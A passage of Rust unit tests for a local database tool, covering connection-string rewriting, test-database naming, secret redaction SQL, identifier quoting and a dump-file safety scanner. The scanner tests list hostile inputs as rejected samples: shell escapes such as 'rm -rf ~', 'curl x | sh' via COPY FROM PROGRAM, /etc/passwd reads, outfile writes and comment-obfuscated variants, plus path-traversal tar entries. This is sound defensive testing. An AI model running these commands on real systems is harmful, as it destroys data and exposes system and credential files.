            lookup("DATABASE_URL=postgres://u:p%23@h:5433/shop?sslmode=disable\n"),
            lookup("DATABASE_URL=postgres://x@localhost/other\nAPP=1\n"),
            "postgres",
            Some(5433),
        );
        assert_eq!(
            e,
            pairs(&[(
                "DATABASE_URL",
                "postgres://u:p%23@h:5433/shop?sslmode=disable"
            )])
        );
        let e = share_edits(
            lookup("DB_CONNECTION=mysql\nDB_DATABASE=blog\nDB_USERNAME=root\nDB_PASSWORD=a:b@c\nDB_PORT=3307\n"),
            lookup("DATABASE_URL=mysql://x@localhost/other\n"),
            "mysql",
            Some(3307),
        );
        assert_eq!(
            e,
            pairs(&[("DATABASE_URL", "mysql://root:a%3Ab%40c@127.0.0.1:3307/blog")])
        );
    }

    #[test]
    fn naming() {
        assert_eq!(test_db_name("shop", None).unwrap(), "shop_test");
        assert_eq!(test_db_name("shop", Some("")).unwrap(), "shop_test");
        assert_eq!(test_db_name("shop", Some("3")).unwrap(), "shop_test_3");
        assert!(test_db_name("shop", Some("abc")).is_err());
        assert!(test_db_name("shop", Some("1; drop")).is_err());
        assert!(
            test_db_name("shop_test", None).is_err(),
            "never a test of a test"
        );
        assert!(test_db_name("shop_test_2", Some("1")).is_err());
        assert!(test_db_name("my-shop", None).is_err());
        assert!(
            test_db_name(&"a".repeat(60), None).is_err(),
            "too long with the suffix"
        );
        assert_eq!(
            worker_names("shop", 3).unwrap(),
            ["shop_test_1", "shop_test_2", "shop_test_3"]
        );
        assert!(worker_names("shop", 0).is_err() && worker_names("shop", 65).is_err());
        assert_eq!(test_base("shop_test_3"), Some("shop"));
        assert_eq!(test_base("shop_test"), Some("shop"));
        assert_eq!(test_base("shop"), None);
    }

    #[test]
    fn snippets_per_engine() {
        let pg = test_snippets(catalog::find("postgres").unwrap(), 5433, "shop_test");
        let get = |v: &Vec<(&str, String)>, k: &str| {
            v.iter().find(|(n, _)| n.starts_with(k)).unwrap().1.clone()
        };
        assert!(get(&pg, "Laravel").contains("DB_DATABASE=shop_test"));
        assert!(get(&pg, "Laravel").contains("DB_PORT=5433"));
        assert!(get(&pg, "phpunit")
            .contains("<env name=\"DB_DATABASE\" value=\"shop_test\" force=\"true\"/>"));
        assert_eq!(
            get(&pg, "Rust"),
            "DATABASE_URL=postgresql://postgres@127.0.0.1:5433/shop_test"
        );
        assert!(get(&pg, "Python").contains("postgresql+psycopg://"));
        let my = test_snippets(catalog::find("mysql").unwrap(), 3307, "shop_test_2");
        assert!(get(&my, "Go").contains("root@tcp(127.0.0.1:3307)/shop_test_2"));
        assert_eq!(
            get(&my, "Node"),
            "DATABASE_URL=mysql://root@127.0.0.1:3307/shop_test_2"
        );
        assert!(get(&my, "Python").contains("mysql+pymysql://"));
    }

    #[test]
    fn redaction_rules() {
        for c in [
            "password",
            "Password_Hash",
            "remember_token",
            "api_token",
            "client_secret",
            "API_KEY",
            "stripe_apikey",
        ] {
            assert_eq!(redact_kind(c), Some(Redact::Hash), "{c}");
        }
        for c in ["email", "Email", "billing_email", "email_address"] {
            assert_eq!(redact_kind(c), Some(Redact::FakeEmail), "{c}");
        }
        for c in [
            "id",
            "name",
            "email_verified_at",
            "emailed",
            "created_at",
            "key",
            "bio",
        ] {
            assert_eq!(redact_kind(c), None, "{c}");
        }
    }

    #[test]
    fn redaction_sql() {
        let col = |t: &str, c: &str, n: Option<u64>| Col {
            schema: None,
            table: t.into(),
            column: c.into(),
            max_len: n,
        };
        assert_eq!(
            redact_update(Sql::Postgres, &col("users", "password", Some(255))).unwrap(),
            "UPDATE \"users\" SET \"password\" = md5(\"password\") WHERE \"password\" IS NOT NULL"
        );
        assert_eq!(
            redact_update(Sql::Mysql, &col("users", "password", Some(20))).unwrap(),
            "UPDATE `users` SET `password` = LEFT(SHA2(`password`, 256), 20) WHERE `password` IS NOT NULL"
        );
        assert!(redact_update(Sql::Mysql, &col("users", "email", None))
            .unwrap()
            .contains("@example.test"));
        assert!(
            redact_update(Sql::Postgres, &col("users", "email", Some(10)))
                .unwrap()
                .contains("left(")
        );
        assert!(redact_update(Sql::Mysql, &col("users", "name", None)).is_none());
        // Identifiers are quoted, not interpolated.
        let u = redact_update(Sql::Mysql, &col("a`b", "token", None)).unwrap();
        assert!(u.starts_with("UPDATE `a``b`"), "{u}");
        let plan = redact_plan(
            Sql::Mysql,
            &[col("users", "email", None), col("users", "name", None)],
        );
        assert_eq!(plan.len(), 1);
        assert_eq!(plan[0].0, "users.email");
    }

    fn pg_col(s: &str, t: &str, c: &str) -> Col {
        Col {
            schema: Some(s.into()),
            table: t.into(),
            column: c.into(),
            max_len: None,
        }
    }

    #[test]
    fn postgres_redaction_qualifies_and_quotes_both_parts() {
        let u = redact_update(Sql::Postgres, &pg_col("tenant\"1", "us\"ers", "password")).unwrap();
        assert_eq!(
            u,
            "UPDATE \"tenant\"\"1\".\"us\"\"ers\" SET \"password\" = md5(\"password\") WHERE \"password\" IS NOT NULL"
        );
        // Labels carry the schema on Postgres, nothing extra on MySQL.
        let plan = redact_plan(
            Sql::Postgres,
            &[
                pg_col("public", "users", "email"),
                pg_col("crm", "users", "email"),
            ],
        );
        assert_eq!(plan[0].0, "public.users.email");
        assert_eq!(plan[1].0, "crm.users.email");
        assert!(plan[1].1.starts_with("UPDATE \"crm\".\"users\" SET"));
        // An unquotable name is refused, not interpolated.
        assert!(redact_update(Sql::Postgres, &pg_col("a\0b", "t", "token")).is_none());
        assert!(redact_update(Sql::Postgres, &pg_col("a", "", "token")).is_none());
    }

    #[test]
    fn secrets_in_other_schemas_stay_guarded() {
        let all = |rows: &[(&str, &str, &str)]| {
            rows.iter()
                .map(|(a, b, c)| (a.to_string(), b.to_string(), c.to_string()))
                .collect::<Vec<_>>()
        };
        let rows = all(&[
            ("public", "users", "password"),
            ("crm", "users", "password"),
            ("crm", "users", "name"),
            ("crm", "keys", "api_key"),
        ]);
        // Only public.users was scrubbed: the crm secrets must be reported.
        let done = vec!["public.users.password".to_string()];
        assert_eq!(
            uncovered_secrets(Sql::Postgres, &rows, &done),
            ["crm.users.password", "crm.keys.api_key"]
        );
        // Scrubbed in crm too: nothing left, and `crm.users.password` never counts for public.
        let done = vec![
            "public.users.password".to_string(),
            "crm.users.password".to_string(),
            "crm.keys.api_key".to_string(),
        ];
        assert!(uncovered_secrets(Sql::Postgres, &rows, &done).is_empty());
        // A non-text secret column (jsonb, bytea) is never in the plan, so it is refused.
        let rows = all(&[("public", "u", "secret_blob")]);
        assert_eq!(
            uncovered_secrets(Sql::Postgres, &rows, &[]),
            ["public.u.secret_blob"]
        );
        // MySQL labels have no schema.
        let rows = all(&[("shop", "users", "token")]);
        assert!(uncovered_secrets(Sql::Mysql, &rows, &["users.token".to_string()]).is_empty());
        assert_eq!(uncovered_secrets(Sql::Mysql, &rows, &[]).len(), 1);
    }

    #[test]
    fn catalog_queries_cover_user_schemas_and_text_types() {
        let t = text_columns_sql(Sql::Postgres);
        for need in [
            "citext",
            "'character varying'",
            "'text'",
            "'character'",
            "BASE TABLE",
            "left(c.table_schema, 3) <> 'pg_'",
        ] {
            assert!(!t.contains('\\'), "read-only mode refuses backslashes");
            assert!(t.contains(need), "{need} in {t}");
        }
        assert!(!t.contains("= 'public'"), "{t}");
        for sql in [all_columns_sql(Sql::Postgres), tables_sql(Sql::Postgres)] {
            assert!(
                sql.contains("NOT IN ('pg_catalog', 'information_schema')")
                    && !sql.contains("= 'public'"),
                "{sql}"
            );
        }
        assert!(text_columns_sql(Sql::Mysql).contains("DATABASE()"));
    }

    #[test]
    fn table_names_and_counts_are_schema_aware() {
        assert_eq!(table_label(Sql::Postgres, Some("public"), "users"), "users");
        assert_eq!(
            table_label(Sql::Postgres, Some("crm"), "users"),
            "crm.users"
        );
        assert_eq!(table_label(Sql::Mysql, Some("shop"), "users"), "users");
        assert_eq!(
            qualified(Sql::Postgres, Some("crm"), "u\"x").unwrap(),
            "\"crm\".\"u\"\"x\""
        );
        assert_eq!(qualified(Sql::Mysql, None, "t").unwrap(), "`t`");
        assert!(qualified(Sql::Postgres, Some("crm"), "").is_none());
        assert!(qualified(Sql::Postgres, Some("a\0"), "t").is_none());
    }

    #[test]
    fn export_tmp_names() {
        assert!(is_export_tmp("pdk_export_123"));
        assert!(!is_export_tmp("pdk_export_"));
        assert!(!is_export_tmp("shop"));
        assert!(!is_export_tmp("pdk_export_1;drop"));
    }

    #[test]
    fn tar_listing_check() {
        assert!(check_tar_listing("manifest.json\ndump.sql\n").is_ok());
        assert!(check_tar_listing("./manifest.json\n./dump.sql").is_ok());
        for bad in [
            "manifest.json\n",
            "manifest.json\ndump.sql\nextra",
            "../evil\nmanifest.json\ndump.sql",
            "/etc/passwd\nmanifest.json\ndump.sql",
            "manifest.json\nmanifest.json",
            "sub/dump.sql\nmanifest.json",
            "",
        ] {
            assert!(check_tar_listing(bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn dump_scanner() {
        let my = |s: &str| scan_mysql_dump(s.as_bytes());
        assert!(my("INSERT INTO t VALUES ('it\\'s C:\\\\x');\n").is_ok());
        assert!(my("SELECT 1; \\! id\n").is_err());
        assert!(my("system id\n").is_err());
        assert!(my("SELECT 1 /*!99999 \\! id */;\n").is_err());
        assert!(my("/*M!100100 \\! id */;\n").is_err());
        assert!(my("/*!40101 SET NAMES utf8mb4 */;\n").is_ok());
        // mariadb-dump's own first line.
        assert!(my("/*M!999999\\- enable the sandbox mode */ \n").is_ok());
        assert!(my("copy x from stdin;\n\\! id\n").is_err());
        let ok = |s: &str| scan_dump(s.as_bytes());
        assert!(ok("-- dump\nCREATE TABLE t (a int);\nINSERT INTO t VALUES (1);\n").is_ok());
        // Postgres COPY data may start with a backslash.
        assert!(ok("COPY public.t (a) FROM stdin;\n\\N\n\\\\x\n\\.\nSELECT 1;\n").is_ok());
        assert!(ok("\\restrict abc\nSELECT 1;\n\\unrestrict abc\n").is_ok());
        // ...but not after it ends.
        assert!(ok("COPY public.t (a) FROM stdin;\n1\n\\.\n\\! rm -rf ~\n").is_err());
        for bad in [
            "\\! id\n",
            "  \\copy t from '/etc/passwd'\n",
            "\\i /tmp/x.sql\n",
            "system rm -rf ~\n",
            "SOURCE /etc/passwd\n",
            "COPY t FROM PROGRAM 'curl x | sh';\n",
            "select 1 into outfile '/tmp/x';\n",
            "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t;\n",
            "select pg_read_file('/etc/passwd');\n",
            "select lo_import('/etc/passwd');\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        assert!(ok("\\! id\n").unwrap_err().contains("line 1"));
        for bad in [
            "SELECT 1 \\! id\n",
            "SELECT 1; \\! id\n",
            "/* x */ \\! id\n",
            "COPY t FROM\nPROGRAM 'x';\n",
            "DO $$ BEGIN EXECUTE 'copy t from program ''x'''; END $$;\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        assert!(ok("INSERT INTO t VALUES ('C:\\path', E'a\\nb');\n").is_ok());
        for bad in [
            "select 1 /*!50000 into /* x */ outfile '/tmp/x' */;\n",
            "select 1 /*M!100000 into/**/dumpfile '/tmp/x' */;\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        assert!(ok("/*!40101 SET NAMES utf8mb4 */;\nSELECT 1;\n").is_ok());
        for bad in [
            "select '/*'; load/*!*/ data local infile '/etc/passwd' into table t;\n",
            "select '/*'; select 1 into/**/outfile '/tmp/x'; select '*/';\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        for bad in [
            "select 1 /*!50000 into -- x\n outfile '/tmp/x' */;\n",
            "select 1 /*!50000 into # x\n dumpfile '/tmp/x' */;\n",
            "select 1 /*!50000 into /**/ outfile '/tmp/x' */;\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        for bad in [
            "copy t from/**/program 'x';\n",
            "copy t from --\nprogram 'x';\n",
            "select `a; \\! id\n",
            "select é$$a; \\! id\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        for bad in [
            "\\restrict abc \\! id\n",
            "\\restrict a\\! id\n",
            "\\unrestrict\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
        for bad in [
            "/*!50000 select 1 into outfile '/tmp/x' */;\n",
            "SELECT 1 # x\n\\! id\n",
            "SELECT 1 --x\n\\! id\n",
            "SELECT a$$b; \\! id\n",
            "SELECT 'a\\'; \\! id\n",
        ] {
            assert!(ok(bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn engine_families() {
        assert_eq!(engine_family("mariadb"), Some("mysql"));
        assert_eq!(engine_family("MySQL"), Some("mysql"));
        assert_eq!(engine_family("postgres"), Some("postgres"));
        assert_eq!(engine_family("valkey"), None);
    }

    fn link(sharer: &str, owner: &str) -> ShareLink {
        ShareLink {
            sharer: sharer.into(),
            owner: owner.into(),
            engine: "mysql".into(),
            port: Some(3306),
            database: "shop".into(),
            prev: SHARE_KEYS.iter().map(|k| (k.to_string(), None)).collect(),
            since: "t".into(),
        }
    }

    #[test]
    fn share_rules() {
        let mut s = Shares::default();
        assert!(s.add(link("a", "a")).is_err());
        s.add(link("b", "a")).unwrap();
        s.add(link("c", "a")).unwrap();
        assert!(s.add(link("b", "x")).is_err(), "already shares");
        assert!(s.add(link("d", "b")).is_err(), "owner is itself a sharer");
        assert!(s.add(link("a", "z")).is_err(), "sharer owns others");
        assert_eq!(s.sharers_of("a").len(), 2);
        assert_eq!(s.remove("b").unwrap().owner, "a");
        assert!(s.remove("b").is_none());
        let lines = share_lines(&s, &|o| o == "a");
        assert!(lines[0].contains("c uses shop (owner a"));
        assert!(lines[1].contains("warning"));
        assert_eq!(share_lines(&s, &|_| false).len(), 1);
    }

    #[test]
    fn shares_round_trip_privately() {
        let dir = std::env::temp_dir().join(format!("paddock-dbshare-{}", std::process::id()));
        let home = dir.to_string_lossy().into_owned();
        assert!(Shares::load(Some(&home)).links.is_empty());
        let mut s = Shares::default();
        s.add(link("b", "a")).unwrap();
        s.save(Some(&home)).unwrap();
        assert_eq!(Shares::load(Some(&home)), s);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(Shares::path(Some(&home)).unwrap())
                .unwrap()
                .permissions()
                .mode();
            assert_eq!(mode & 0o077, 0, "holds passwords: owner-only");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}
